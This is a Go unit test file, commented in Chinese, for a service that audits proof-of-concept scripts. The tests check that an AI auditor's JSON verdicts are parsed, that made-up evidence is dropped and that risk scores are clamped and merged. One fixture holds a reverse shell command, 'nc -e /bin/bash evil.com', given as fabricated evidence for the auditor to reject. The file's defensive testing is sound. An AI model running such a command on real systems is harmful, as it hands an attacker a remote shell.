package service

// PocAuditService 离线单测：L2 严格 JSON 解析、证据逐字校验（硬规则 5：
// 引用必须能在原文找到，否则降置信度）、L1/L2 合并口径、档位白名单。
// 不触网不连库；真实模型调用路径由开关 intel.audit.l2_enabled 管控（默认关）。

import (
	"strings"
	"testing"

	"github.com/c1ayooo/4zreark/repo"
)

const l2SampleSource = `import requests

def check(url):
    r = requests.get(url + "/admin", timeout=5)
    if r.status_code == 200 and "token" in r.text:
        return True
    return False
`

func TestDecodeL2VerdictValidWithRealEvidence(t *testing.T) {
	raw := "```json\n{\"risk_level\":\"dangerous\",\"poison_risk\":85,\"quality_score\":72," +
		"\"hits\":[{\"file\":\"poc.py\",\"line\":4,\"rule\":\"凭据窃取\",\"snippet\":\"requests.get(url + \\\"/admin\\\", timeout=5)\"}]," +
		"\"reason\":\"携带额外回传\"}\n```"
	res := decodeL2Verdict(raw, l2Input{Filename: "poc.py", Content: l2SampleSource})
	if res.RiskLevel != "dangerous" {
		t.Fatalf("risk = %s, want dangerous", res.RiskLevel)
	}
	if res.PoisonRisk != 85 || res.QualityScore != 72 {
		t.Fatalf("分数 = %d/%d, want 85/72", res.PoisonRisk, res.QualityScore)
	}
	if res.Degraded {
		t.Fatal("逐字命中的证据不应降置信度")
	}
	if len(res.Hits) != 1 || res.Hits[0].Line != 4 || res.Hits[0].File != "poc.py" {
		t.Fatalf("hits = %+v", res.Hits)
	}
}

// 编造的摘录必须剔除；全部证据被剔除后 dangerous 降为 suspicious、投毒风险封顶 59。
func TestDecodeL2VerdictFabricatedEvidenceDegrades(t *testing.T) {
	raw := `{"risk_level":"dangerous","poison_risk":95,"quality_score":60,` +
		`"hits":[{"file":"poc.py","line":1,"rule":"反弹 shell","snippet":"nc -e /bin/bash evil.com"}],` +
		`"reason":"声称有反弹 shell"}`
	res := decodeL2Verdict(raw, l2Input{Filename: "poc.py", Content: l2SampleSource})
	if !res.Degraded {
		t.Fatal("证据不在原文应标记降置信度")
	}
	if len(res.Hits) != 0 {
		t.Fatalf("编造证据应被剔除，got %+v", res.Hits)
	}
	if res.RiskLevel != "suspicious" {
		t.Fatalf("risk = %s, 证据全被剔除后 dangerous 应降为 suspicious", res.RiskLevel)
	}
	if res.PoisonRisk > 59 {
		t.Fatalf("poison_risk = %d, 降置信度后应 <=59", res.PoisonRisk)
	}
	if !strings.Contains(res.Reason, "降置信度") {
		t.Fatalf("理由应说明降置信度: %q", res.Reason)
	}
}

func TestDecodeL2VerdictInvalidJSONFallsBackToSuspicious(t *testing.T) {
	res := decodeL2Verdict("这不是 JSON", l2Input{Filename: "poc.py", Content: l2SampleSource})
	if res.RiskLevel != "suspicious" {
		t.Fatalf("risk = %s, 坏 JSON 应按 suspicious 兜底", res.RiskLevel)
	}
	if res.PoisonRisk != 30 {
		t.Fatalf("poison_risk = %d, want 30（兜底值）", res.PoisonRisk)
	}
}

func TestDecodeL2VerdictClampsAndNormalizes(t *testing.T) {
	raw := `{"risk_level":"VERY_BAD","poison_risk":300,"quality_score":-5,"hits":[],"reason":"x"}`
	res := decodeL2Verdict(raw, l2Input{Filename: "poc.py", Content: l2SampleSource})
	if res.RiskLevel != "suspicious" {
		t.Fatalf("认不出的档位应归 suspicious, got %s", res.RiskLevel)
	}
	if res.PoisonRisk != 100 || res.QualityScore != 0 {
		t.Fatalf("分数未夹取: %d/%d", res.PoisonRisk, res.QualityScore)
	}
}

func TestMergeL1L2WorstWins(t *testing.T) {
	l1 := IntelAuditResult{
		PocID: 7, Level: "L1", RiskLevel: "suspicious", PoisonRisk: 40,
		QualityScore: 65, QualityGrade: "C",
		Hits:   []repo.IntelAuditHit{{File: "a.py", Line: 1, Rule: "L1 规则", Snippet: "eval(x)"}},
		Reason: "混淆（chr 数值拼接）",
	}
	l2 := l2Result{
		RiskLevel: "safe", PoisonRisk: 0, QualityScore: 90,
		Hits:   []repo.IntelAuditHit{{File: "a.py", Line: 2, Rule: "AI 可疑代码", Snippet: "requests.get(url)"}},
		Reason: "结构清晰",
	}
	merged := mergeL1L2(l1, l2, "test-model")
	if merged.Level != "L2" || merged.Model != "test-model" {
		t.Fatalf("level/model = %s/%s, want L2/test-model", merged.Level, merged.Model)
	}
	if merged.RiskLevel != "suspicious" {
		t.Fatalf("风险应取更严档: %s", merged.RiskLevel)
	}
	if merged.PoisonRisk != 40 {
		t.Fatalf("投毒风险应取最大值口径: %d", merged.PoisonRisk)
	}
	if merged.QualityScore != 90 || merged.QualityGrade != "S" {
		t.Fatalf("质量分应取高值并重分档: %d/%s", merged.QualityScore, merged.QualityGrade)
	}
	if len(merged.Hits) != 2 {
		t.Fatalf("命中应合并: %+v", merged.Hits)
	}
	if !strings.Contains(merged.Reason, "混淆（chr 数值拼接）") || !strings.Contains(merged.Reason, "AI: 结构清晰") {
		t.Fatalf("理由应拼接两阶段: %q", merged.Reason)
	}
}

func TestMergedRiskAggregationAcrossFiles(t *testing.T) {
	agg := l2Result{RiskLevel: "safe", Hits: []repo.IntelAuditHit{}}
	mergedRisk(l2Result{RiskLevel: "suspicious", PoisonRisk: 40, QualityScore: 50}, &agg)
	mergedRisk(l2Result{RiskLevel: "dangerous", PoisonRisk: 90, QualityScore: 60}, &agg)
	mergedRisk(l2Result{RiskLevel: "safe", PoisonRisk: 10, QualityScore: 30}, &agg)
	if agg.RiskLevel != "dangerous" || agg.PoisonRisk != 90 || agg.QualityScore != 60 {
		t.Fatalf("聚合 = %s/%d/%d, want dangerous/90/60", agg.RiskLevel, agg.PoisonRisk, agg.QualityScore)
	}
}

func TestNormalizeRiskWhitelist(t *testing.T) {
	cases := map[string]string{
		"safe": "safe", "DANGEROUS": "dangerous", " suspicious ": "suspicious",
		"whatever": "suspicious", "": "suspicious",
	}
	for in, want := range cases {
		if got := normalizeRisk(in); got != want {
			t.Fatalf("normalizeRisk(%q) = %q, want %q", in, got, want)
		}
	}
}
